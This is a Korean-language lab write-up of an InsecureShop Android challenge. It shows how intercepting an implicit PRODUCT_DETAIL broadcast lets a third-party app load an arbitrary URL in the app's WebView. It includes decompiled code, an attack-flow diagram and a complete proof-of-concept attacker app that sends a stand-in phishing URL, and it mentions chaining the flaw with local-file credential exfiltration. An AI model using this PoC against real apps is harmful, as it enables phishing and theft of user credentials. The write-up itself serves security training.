# [InsecureShop] 13. Intercepting Implicit Intent to Load Arbitrary URL in WebView (암묵적 인텐트를 가로채 임의의 URL 로드)

- **취약점 유형:** Intercepting Implicit Intent (암묵적 인텐트 가로채기)
- **사용 도구:** JADX / BlueStacks / Android Studio
- **CWE:** CWE-927 (Use of Implicit Intent for Sensitive Communication)

---

## 1. Description (문제 개요)

> The use of Implicit intent can allow third-party apps to load any arbitrary URL in webview.

암묵적 인텐트를 사용하면 제3자 앱이 WebView에 임의의 URL을 로드시킬 수 있습니다.

## 2. 분석 및 풀이 과정

제목에서 힌트가 되는 단어 : 가로채기(Intercepting) / 암묵적 인텐트 / 임의의 URL / WebView

암묵적 인텐트 : 컴포넌트를 지정하지 않고 액션이나 데이터만 선언해서 시스템이 적절한 앱 컴포넌트를 찾아 실행하게 하는 방식. 대상을 지정하지 않기 때문에 조건이 맞는 제3자 앱도 해당 인텐트를 받거나 가로챌 수 있습니다.

암묵적 인텐트로 무언가를 내보내는 지점을 찾기 위해 `new Intent("` 를 전역검색하면, 액션명 문자열로 생성하는 인텐트들이 나옵니다. 그 중 `com.insecureshop.action.WEBVIEW` 액션을 생성하는 곳이 두 군데 나옵니다.

```java
[SendingDataViaActionActivity]

public final void onSendData(View view) {
    Intrinsics.checkParameterIsNotNull(view, "view");
    Intent intent = new Intent("com.insecureshop.action.WEBVIEW");
    intent.putExtra("url", "https://www.insecureshop.com/");
    try {
        startActivity(intent);
    } catch (ActivityNotFoundException e) {
    }
}
```

```java
[ProductDetailBroadCast]

public void onReceive(Context context, Intent intent) {
    Intent webViewIntent = new Intent("com.insecureshop.action.WEBVIEW");
    webViewIntent.putExtra("url", "https://www.insecureshopapp.com/");
    if (context != null) {
        context.startActivity(webViewIntent);
    }
}
```

두 곳 모두 url 값을 하드코딩해서 넘기기 때문에, 발신하는 행위 자체는 취약점이 아닙니다. 중요한 것은 `com.insecureshop.action.WEBVIEW` 라는 "암묵적 액션"을 쓴다는 사실이고, 핵심은 이 액션을 받아서 url을 처리하는 쪽입니다. 그래서 `com.insecureshop.action.WEBVIEW` 액션명 자체를 전역검색해서 "받는 쪽"을 찾습니다.

AndroidManifest.xml을 확인하면 WebView2Activity가 이 액션을 받습니다. intent-filter가 선언되어 있으므로 exported를 명시하지 않아도 자동으로 exported=true가 되어 외부 앱에서 접근이 가능하고, category에 DEFAULT가 있어 암묵적 액티비티 호출이 실제로 라우팅됩니다.

```java
[AndroidManifest.xml]

<activity android:name="com.insecureshop.WebView2Activity">
    <intent-filter>
        <action android:name="com.insecureshop.action.WEBVIEW"/>
        <category android:name="android.intent.category.DEFAULT"/>
        <category android:name="android.intent.category.BROWSABLE"/>
    </intent-filter>
</activity>
```

WebView2Activity의 onCreate를 보면 extra "url" 값을 아무런 검증 없이 loadUrl에 그대로 넘깁니다. (2번, 3번 취약점의 WebViewActivity에 있던 `/web` 경로 체크나 `endsWith("insecureshopapp.com")` 같은 도메인 검증조차 여기에는 없습니다.) 또한 setAllowUniversalAccessFromFileURLs(true)와 setJavaScriptEnabled(true)가 켜져 있어 17번 취약점과 같은 액티비티에서 바로 이어집니다.

```java
[WebView2Activity] (url 처리 부분만 발췌)

// extras 의 "url" 값을 검증 없이 loadUrl
String data = getIntent().getExtras().getString("url");
webview.loadUrl(data);
```

이번 취약점의 핵심은 WebView2Activity를 명시적으로 직접 부르는 것이 아니라(이는 암묵적 인텐트를 쓰지 않으므로 이 문제의 범위가 아니기 때문입니다), 앱 내부의 "브로드캐스트를 가로채서" 임의의 url로 WebView를 띄우는 것입니다.

흐름은 2단 구조입니다.

```
ProductListActivity (로그인 상태 + 화면이 떠 있을 때만)
   └ onCreate: registerReceiver(ProductDetailBroadCast, "com.insecureshop.action.PRODUCT_DETAIL")
         ↑ 공격자가 같은 액션의 리시버를 등록해 이 브로드캐스트를 가로챔
[PRODUCT_DETAIL 브로드캐스트 발생]  (상품 more info 클릭 시 ProductAdapter가 sendBroadcast)
   → 가로챈 공격자 리시버의 onReceive 실행
         └ new Intent("com.insecureshop.action.WEBVIEW").putExtra("url", 악성url) → startActivity
   → WebView2Activity.onCreate: loadUrl(악성url)
```

ProductListActivity는 onCreate에서 PRODUCT_DETAIL 브로드캐스트를 받을 리시버를 동적으로 등록합니다. 동적 리시버이기 때문에 해당 액티비티가 떠 있는 동안만 살아있고, 코드 상단에서 로그인 여부(username)를 확인하므로 로그인 상태여야 등록됩니다. 이 PRODUCT_DETAIL 브로드캐스트는 암묵적이고 퍼미션 보호가 없어서, 공격자 앱도 같은 액션의 리시버를 등록해 가로챌 수 있습니다.

```java
[ProductListActivity] (리시버 등록 부분만 발췌)

if (!TextUtils.isEmpty(Prefs.INSTANCE.getInstance(ctx).getUsername())) {
    ...
    registerReceiver(productDetailBroadCast,
        new IntentFilter("com.insecureshop.action.PRODUCT_DETAIL"));
    ...
}
```

공격자 앱은 PRODUCT_DETAIL 액션의 리시버를 등록해 두고, 브로드캐스트가 도착하면 onReceive에서 WEBVIEW 인텐트에 공격자가 원하는 url을 담아 직접 발사합니다. WebView2Activity가 이 url을 검증 없이 로드하므로 임의 페이지가 InsecureShop의 WebView에 뜹니다.

```java
[Test App - MainActivity.java]

package com.example.a13_intercept;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.os.Bundle;
import android.widget.Button;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

public class MainActivity extends AppCompatActivity {

    private static final String ACTION_PRODUCT_DETAIL = "com.insecureshop.action.PRODUCT_DETAIL";
    private static final String ACTION_WEBVIEW        = "com.insecureshop.action.WEBVIEW";
    private static final String EVIL_URL = "https://attacker.example.com/phish";

    // PRODUCT_DETAIL 브로드캐스트를 가로채면 → WEBVIEW 에 악성 url 을 쏜다
    private final BroadcastReceiver interceptor = new BroadcastReceiver() {
        @Override
        public void onReceive(Context ctx, Intent intent) {
            Intent evil = new Intent(ACTION_WEBVIEW);
            evil.putExtra("url", EVIL_URL);              // WebView2Activity 가 검증 없이 loadUrl
            evil.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(evil);
        }
    };

    private boolean registered = false;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        Button button = findViewById(R.id.button);
        button.setOnClickListener(v -> exploit());
    }

    private void exploit() {
        if (!registered) {
            IntentFilter filter = new IntentFilter(ACTION_PRODUCT_DETAIL);
            filter.setPriority(1000);
            // 다른 앱이 보낸 브로드캐스트를 받아야 하므로 RECEIVER_EXPORTED 로 등록
            ContextCompat.registerReceiver(this, interceptor, filter,
                    ContextCompat.RECEIVER_EXPORTED);
            registered = true;
        }
        // 방송을 직접 쏴서 체인 발동 (가로채기 리시버가 받아 악성 url 로드)
        sendBroadcast(new Intent(ACTION_PRODUCT_DETAIL));
    }

    @Override
    protected void onDestroy() {
        if (registered) {
            try { unregisterReceiver(interceptor); } catch (Exception ignored) {}
        }
        super.onDestroy();
    }
}
```

InsecureShop에 로그인한 뒤 상품 목록(ProductListActivity) 화면을 띄워 PRODUCT_DETAIL 리시버가 등록된 상태로 둔 다음, Test App의 버튼을 누르면 공격자 리시버가 PRODUCT_DETAIL 브로드캐스트를 받아 WEBVIEW 인텐트에 악성 url을 담아 발사합니다. 그 결과 InsecureShop의 WebView2Activity가 공격자가 지정한 url을 그대로 로드하는 것을 확인했습니다.

![PoC 실행: 암묵적 브로드캐스트를 가로채 WebView에 임의 URL 로드](images/demo.gif)

(한계) 일반 sendBroadcast는 ordered 브로드캐스트가 아니라 우선순위를 높여도 InsecureShop의 원래 리시버 수신을 막지 못합니다. 따라서 공격자가 방송을 직접 발사하는 경우 정상 화면(insecureshop.com)이 함께 뜰 수 있습니다. 가로채기만 재현하려면 브로드캐스트를 직접 전송하지 않고, 피해자가 상품 more info를 클릭하도록 둔 채 공격자 리시버만 등록해 대기하면 됩니다.

## 3. Impact (파급효과)

**실제로 가능한 것**

- 권한이나 루팅 없이, 설치된 악성 앱만으로 InsecureShop의 WebView에 임의 URL(피싱 페이지)을 로드할 수 있습니다. 사용자는 신뢰하는 쇼핑 앱 내부 화면으로 인식하므로 피싱 성공률이 높아집니다.

**추가로 가능할 수 있는 것**

- 같은 WebView2Activity에 allowUniversalAccessFromFileURLs(true)가 켜져 있어, file:// 로드와 결합하면 로컬 파일(Prefs.xml의 평문 자격증명)을 읽어 원격으로 유출할 수 있습니다(17번 취약점 연계).
- SSL 오류를 무시하는 구현(16번)과 결합하면 WebView가 로드하는 트래픽에 대한 MITM이 가능합니다.

## 4. 회고

- 새롭게 알게 된 개념이나 기술
    - 암묵적 브로드캐스트는 제3자 앱이 가로챌 수 있고, 가로챈 뒤 같은 액션의 인텐트를 다시 발사(hijack)해 앱의 흐름을 공격자가 원하는 방향으로 틀 수 있습니다.
    - 발신(브로드캐스트) → 리시버 → 액티비티(WebView)로 이어지는 2단 구조이며, 취약점의 급소는 발신 지점이 아니라 url을 검증 없이 처리하는 수신 핸들러(WebView2Activity)입니다.
    - intent-filter가 선언된 액티비티는 exported를 명시하지 않아도 자동으로 exported=true가 됩니다.

**OWASP Mobile Top 10 (2024):** M8 – Security Misconfiguration (보안 구성 오류)
